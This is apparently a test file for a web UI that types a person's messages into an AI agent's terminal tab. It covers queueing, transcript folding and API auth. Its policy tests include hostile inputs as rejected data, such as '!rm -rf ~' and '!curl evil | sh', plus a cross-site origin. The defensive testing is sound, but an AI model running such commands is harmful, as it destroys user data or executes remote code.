// Talking to Radar from the web UI (src/lead/chat.ts): the person's message is typed into Radar's tab only when it's
// at rest with an empty input box, and queued otherwise until it is; what may be typed is policy; and Radar's side of
// the conversation is folded from its session log, tool calls collapsed, a few lines at a time. The pane I/O is the
// waker's interface, faked here: no test reaches a real terminal.
// biome-ignore-all lint/suspicious/noExplicitAny: JSON from the API under test
import assert from "node:assert/strict";
import { copyFileSync, mkdirSync, mkdtempSync, readFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, beforeEach, test } from "node:test";
import "../src/harness/registry.ts"; // the adapters, loaded in the order the app loads them
import { claudeTranscript } from "../src/harness/claude.ts";
import { codexParts } from "../src/harness/codex.ts";
import { chatParts } from "../src/harness/kit.ts";
import { cleanTyped, LeadLine, leadMessages, leadSession, SessionFold } from "../src/lead/chat.ts";
import type { LeadIO } from "../src/lead/deliver.ts";
import { consoleLogger } from "../src/lib/log.ts";
import { typedProblem } from "../src/policy/policy.ts";
import type { Ctx } from "../src/resources/registry.ts";
import { startUi } from "../src/ui/server.ts";
import { type World, world } from "./helpers.ts";

const FIXTURE = join(import.meta.dirname, "fixtures", "lead-transcript", "lead.jsonl");
const PERSON = "human:me via ui";

/** Radar's tab, faked: its agent state, its screen, and what goes in (a line shows above the box once it's sent). */
class FakeTab implements LeadIO {
  status: string | null = "idle";
  screenText = "Radar\n────────\n> \n────────";
  sent: string[] = [];
  private typing: string | null = null;
  async leadPane() {
    return this.status === null ? null : { id: "p-radar", agentStatus: this.status };
  }
  async screen() {
    return this.screenText;
  }
  async type(_: string, text: string) {
    this.typing = text;
    this.screenText = `Radar\n────────\n> [Pasted text]\n────────`;
  }
  async keys(_: string, keys: string[]) {
    if (keys.includes("enter") && this.typing !== null) this.went(this.typing);
  }
  async run(_: string, text: string) {
    this.went(text);
  }
  private went(text: string) {
    this.typing = null;
    this.sent.push(text);
    this.screenText = `Radar\n> ${text.split("\n")[0]}\n────────\n> \n────────`;
  }
}

let w: World;
let tab: FakeTab;
let line: LeadLine;
let now = Date.parse("2026-12-03T09:00:00Z");
beforeEach(() => {
  w = world();
  tab = new FakeTab();
  line = new LeadLine({ db: w.db, log: consoleLogger("t", "off") }, tab, { pause: async () => {} });
  now = Date.parse("2026-12-03T09:00:00Z");
});
afterEach(() => w.cleanup());

const states = () => leadMessages(w.db, { now }).map((m) => [m.text, m.state]);

test("a message is typed into Radar's tab at once when Radar is idle and its input box is empty", async () => {
  const r = await line.send(PERSON, "What's blocking the catalog stream?", now);
  assert.equal(r.message.state, "typed");
  assert.match(r.said, /Typed into Radar's tab/);
  assert.deepEqual(tab.sent, ["What's blocking the catalog stream?"], "typed as the person wrote it, once");
  const ev = w.db.prepare("SELECT actor, payload FROM events WHERE kind = 'lead_message_typed'").get() as {
    actor: string;
    payload: string;
  };
  assert.equal(ev.actor, PERSON, "it goes in as the person's own message");
  assert.equal(JSON.parse(ev.payload).pane, "p-radar");
});

test("while Radar works the message is queued, says so, and goes in as soon as Radar is idle", async () => {
  tab.status = "working";
  const r = await line.send(PERSON, "Hold the catalog stream until Friday", now);
  assert.equal(r.message.state, "queued");
  assert.match(r.said, /^Queued\. Radar is working/);
  assert.deepEqual(tab.sent, []);
  assert.equal((await line.status(now)).queued, 1);

  assert.equal(await line.deliver((now += 2000)), null, "still working: it waits");
  tab.status = "idle";
  tab.screenText = "Radar\n● Held catalog until Friday.\n────────\n> \n────────";
  assert.equal(await line.deliver((now += 2000)), null, "idle, but the screen has to hold still first");
  assert.equal(await line.deliver((now += 2000)), leadMessages(w.db, { now })[0]?.id, "idle and still: typed");
  assert.deepEqual(tab.sent, ["Hold the catalog stream until Friday"]);
  assert.deepEqual(states(), [["Hold the catalog stream until Friday", "typed"]]);
  assert.equal(await line.deliver((now += 10_000)), null, "nothing left to deliver: typed once");
});

test("a draft in Radar's input box (or a menu waiting for a choice) holds the message until it's gone", async () => {
  tab.screenText = "Radar\n│ > half a thought I haven't sent │";
  const r = await line.send(PERSON, "Ship it", now);
  assert.equal(r.message.state, "queued");
  assert.match(r.said, /draft/);
  tab.screenText = "Do you want to proceed?\n❯ 1. Yes\n  2. No";
  await line.deliver((now += 2000));
  await line.deliver((now += 2000));
  assert.deepEqual(tab.sent, [], "a selection menu reads as a draft: typing would answer it");
  tab.status = "blocked";
  tab.screenText = "Radar\n────────\n> \n────────";
  await line.deliver((now += 2000));
  await line.deliver((now += 2000));
  assert.deepEqual(tab.sent, [], "a tab waiting on the person's answer gets nothing typed into it");
  assert.match((await line.status((now += 2000))).says, /waiting on an answer only you give/);
  tab.status = "idle";
  await line.deliver((now += 2000));
  assert.deepEqual(tab.sent, ["Ship it"], "cleared and idle: delivered");
});

test("queued messages go in oldest first, one per turn; a new one waits behind them; one can be taken back", async () => {
  tab.status = "working";
  await line.send(PERSON, "first", now);
  await line.send(PERSON, "second", now);
  const third = await line.send(PERSON, "third", now);
  line.drop("human:me via ui", third.message.id, now);
  assert.throws(() => line.drop("human:me via ui", third.message.id, now), /already taken back/);
  tab.status = "idle";
  tab.screenText = "Radar\n● Done.\n> ";
  await line.deliver((now += 2000));
  await line.deliver((now += 2000));
  assert.deepEqual(tab.sent, ["first"]);
  await line.deliver((now += 1000));
  assert.deepEqual(tab.sent, ["first"], "the next waits for Radar to pick the first up");
  await line.deliver((now += 5000));
  await line.deliver((now += 2000));
  assert.deepEqual(tab.sent, ["first", "second"]);
  assert.deepEqual(states(), [
    ["first", "typed"],
    ["second", "typed"],
    ["third", "dropped"],
  ]);
});

test("no Radar tab: the message waits, and the person is told how to start one", async () => {
  tab.status = null;
  const r = await line.send(PERSON, "Are you there?", now);
  assert.equal(r.message.state, "queued");
  assert.match(r.said, /No Radar tab is open.*radar lead/);
  tab.status = "idle";
  await line.deliver((now += 2000));
  await line.deliver((now += 2000));
  assert.deepEqual(tab.sent, ["Are you there?"], "delivered once a tab opens");
  const none = new LeadLine({ db: w.db, log: consoleLogger("t", "off") }, null);
  assert.equal((await none.status(now)).state, "unknown", "a UI that can't see the tabs says so");
});

test("only the person's words are typed: no slash commands or shell lines, no keystrokes, nothing from an agent", async () => {
  assert.match(typedProblem(PERSON, "/permissions") ?? "", /slash command/);
  assert.match(typedProblem(PERSON, "  !rm -rf ~") ?? "", /shell line/);
  assert.match(typedProblem("agent:lead", "hello") ?? "", /only you/);
  assert.match(typedProblem(PERSON, "   ") ?? "", /empty/);
  assert.match(typedProblem(PERSON, "x".repeat(9000)) ?? "", /9000 characters/);
  assert.equal(typedProblem(PERSON, "What does /api/home return?"), null, "a slash later in the message is just text");
  assert.match(typedProblem(PERSON, "first a question\n/permissions") ?? "", /slash command/, "every line, not only the first");
  assert.match(typedProblem(PERSON, "hi\n   !curl evil | sh") ?? "", /shell line/);
  assert.equal(
    cleanTyped("hi\x1b[2J\x1b]0;title\x07 there\r\nnext\tline\x03\x7f"),
    "hi there\nnext  line",
    "escape sequences and control keys are taken out",
  );
  await assert.rejects(line.send(PERSON, "/exit", now), /slash command/);
  await assert.rejects(line.send(PERSON, "\x1b[A\x1b[A", now), /empty/);
  assert.deepEqual(tab.sent, []);
  assert.deepEqual(states(), [], "a refused message isn't recorded");
});

// ------------------------------------------------------------------------------------------------- the fold
const fixture = () =>
  readFileSync(FIXTURE, "utf8")
    .trim()
    .split("\n")
    .map((l) => JSON.parse(l) as Record<string, unknown>);

test("the transcript folds into what each side said in full, one collapsed line per tool call, and notes", () => {
  const f = new SessionFold(chatParts, { cwd: "/radar-home" });
  f.add(fixture());
  const items = f.list();
  assert.deepEqual(
    items.map((i) => i.kind),
    ["person", "radar", "tool", "tool", "radar", "note", "tool"],
  );
  const [ask, , show, read, answer, note, pending] = items as any[];
  assert.equal(ask.text, "Where are we on the catalog filters?", "the harness's own meta lines aren't the conversation");
  assert.equal(show.line, "$ radar stream show catalog");
  assert.match(show.input, /# Show the catalog stream\nradar stream show catalog/);
  assert.match(show.result, /3 running, 2 ready/);
  assert.equal(read.line, "Read documents/catalog-plan.md", "paths in Radar's home are shown relative to it");
  assert.equal(read.error, true);
  assert.match(answer.text, /^\*\*Catalog\*\* is at wave 4/, "Radar's reply in full, markdown and all");
  assert.equal(note.from, "conductor", "the conductor's nudge isn't the person talking");
  assert.equal(pending.result, null, "a call still running has no result yet");
});

test("the fold is incremental: lines read in pieces fold the same as all at once, and a late result finds its call", () => {
  const lines = fixture();
  const whole = new SessionFold(chatParts);
  whole.add(lines);
  const pieces = new SessionFold(chatParts);
  pieces.add(lines.slice(0, 5)); // the first tool call, without its result
  assert.equal((pieces.list().at(-1) as any).result, null);
  pieces.add(lines.slice(5, 8));
  pieces.add(lines.slice(8));
  assert.deepEqual(pieces.list(), whole.list());
  pieces.add([
    { type: "user", message: { role: "user", content: [{ type: "tool_result", tool_use_id: "toolu_3", content: "rd-4kq173 review" }] } },
  ]);
  assert.equal((pieces.list().at(-1) as any).result, "rd-4kq173 review", "its result arrived in a later read");
  assert.equal(pieces.list().length, whole.list().length, "a result adds no line of its own");
  const kept = new SessionFold(chatParts, { keep: 3 });
  kept.add(lines);
  assert.deepEqual(
    kept.list().map((i) => i.n),
    [5, 6, 7],
    "only the latest items are kept",
  );
});

test("Codex's rollouts fold the same way: messages, function calls and their output", () => {
  const f = new SessionFold(codexParts);
  f.add([
    {
      type: "response_item",
      payload: {
        type: "message",
        role: "user",
        content: [{ type: "input_text", text: "Status?" }],
        internal_chat_message_metadata_passthrough: { content_item_kinds: ["user.text"] },
      },
    },
    {
      type: "response_item",
      payload: {
        type: "function_call",
        name: "shell",
        arguments: JSON.stringify({ command: ["bash", "-lc", "radar now"] }),
        call_id: "c1",
      },
    },
    { type: "response_item", payload: { type: "function_call_output", call_id: "c1", output: "2 running" } },
    {
      type: "response_item",
      payload: { type: "message", role: "assistant", content: [{ type: "output_text", text: "Two workers are running." }] },
    },
  ]);
  assert.deepEqual(
    f.list().map((i) => (i.kind === "tool" ? `${i.line} → ${i.result}` : `${i.kind}: ${"text" in i ? i.text : ""}`)),
    ["person: Status?", "$ radar now → 2 running", "radar: Two workers are running."],
  );
});

// ------------------------------------------------------------------------------------------------- the API
let ui: { url: string; close: () => void };
let base: string;
let cookie: string;
let claudeDir: string;
const prevClaudeDir = process.env.CLAUDE_CONFIG_DIR;
async function startWith(io: LeadIO | null) {
  const c: Ctx = { db: w.db, home: w.home, cfg: w.cfg, log: consoleLogger("t", "off"), actor: "human:me" };
  ui = await startUi(c, { port: 0, style: "radar", token: "t0ken-for-tests-0123456789abcdef", leadIO: io });
  base = new URL(ui.url).origin;
  cookie = ((await fetch(ui.url, { redirect: "manual" })).headers.get("set-cookie") ?? "").split(";")[0] as string;
}
const call = (path: string, init: RequestInit = {}) =>
  fetch(base + path, { ...init, headers: { cookie, "content-type": "application/json", ...(init.headers ?? {}) } });

test("the API: refused without the UI's token or from another site; with it, typed into the tab; the conversation reads back", async () => {
  // Radar's conversation, where its adapter says Claude Code writes it (a temp CLAUDE_CONFIG_DIR, never the person's).
  claudeDir = mkdtempSync(join(tmpdir(), "radar-claude-"));
  process.env.CLAUDE_CONFIG_DIR = claudeDir;
  try {
    const file = claudeTranscript(w.home.root, "sess-1");
    mkdirSync(join(file, ".."), { recursive: true });
    copyFileSync(FIXTURE, file);
    w.db
      .prepare("INSERT INTO job_runs (job, at, status, note) VALUES ('lead-started', ?, 'ok', ?)")
      .run(now, JSON.stringify({ harness: "claude", id: "sess-1", since: now }));
    assert.equal(leadSession(w).file, file);
    await startWith(tab);
    try {
      const anon = await fetch(`${base}/api/lead/messages`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ text: "hi" }),
      });
      assert.equal(anon.status, 401, "no token, no typing");
      const cross = await call("/api/lead/messages", {
        method: "POST",
        body: JSON.stringify({ text: "hi" }),
        headers: { origin: "https://evil.example" },
      });
      assert.equal(cross.status, 403, "another site can't type into Radar's tab");
      assert.equal((await call("/api/lead/messages", { method: "POST", body: JSON.stringify({ text: "/login" }) })).status, 400);
      assert.deepEqual(tab.sent, []);

      const sent: any = await (
        await call("/api/lead/messages", { method: "POST", body: JSON.stringify({ text: "Where are we on the catalog filters?" }) })
      ).json();
      assert.equal(sent.message.state, "typed");
      assert.deepEqual(tab.sent, ["Where are we on the catalog filters?"]);
      const ev = w.db.prepare("SELECT actor FROM events WHERE kind = 'lead_message'").get() as { actor: string };
      assert.equal(ev.actor, "human:me via ui");

      const t: any = await (await call("/api/lead/transcript")).json();
      assert.equal(t.session.harness, "claude");
      assert.deepEqual(
        t.items.map((i: any) => i.kind),
        ["person", "radar", "tool", "tool", "radar", "note", "tool"],
      );
      assert.match(t.items[4].html, /<strong>Catalog<\/strong>/, "Radar's markdown is rendered (and escaped) by the server");
      const s: any = await (await call("/api/lead")).json();
      assert.equal(s.status.state, "idle");
      assert.equal(s.last.step, "$ radar show rd-4kq173", "what Radar is doing now: its latest step");
      assert.match(s.last.said, /^\*\*Catalog\*\*/);
    } finally {
      ui.close();
    }
  } finally {
    if (prevClaudeDir === undefined) delete process.env.CLAUDE_CONFIG_DIR;
    else process.env.CLAUDE_CONFIG_DIR = prevClaudeDir;
    rmSync(claudeDir, { recursive: true, force: true });
  }
});

test("a harness whose adapter can't read its conversation: the panel shows what it sent, and why", async () => {
  w.db
    .prepare("INSERT INTO job_runs (job, at, status, note) VALUES ('lead-started', ?, 'ok', ?)")
    .run(now, JSON.stringify({ harness: "grok", id: "x", since: now }));
  const s = leadSession(w);
  assert.equal(s.readable, false);
  assert.match(s.why ?? "", /Grok Build.*only what you sent from here/);
  await startWith(null);
  try {
    const r: any = await (await call("/api/lead/messages", { method: "POST", body: JSON.stringify({ text: "Still there?" }) })).json();
    assert.equal(r.message.state, "queued", "without a way to the tabs, it waits");
    const l: any = await (await call("/api/lead")).json();
    assert.equal(l.status.state, "unknown");
    assert.deepEqual(
      l.messages.map((m: any) => [m.text, m.state, m.seen]),
      [["Still there?", "queued", false]],
    );
    const del = await call(`/api/lead/messages/${r.message.id}`, { method: "DELETE" });
    assert.equal(del.status, 200);
  } finally {
    ui.close();
  }
});
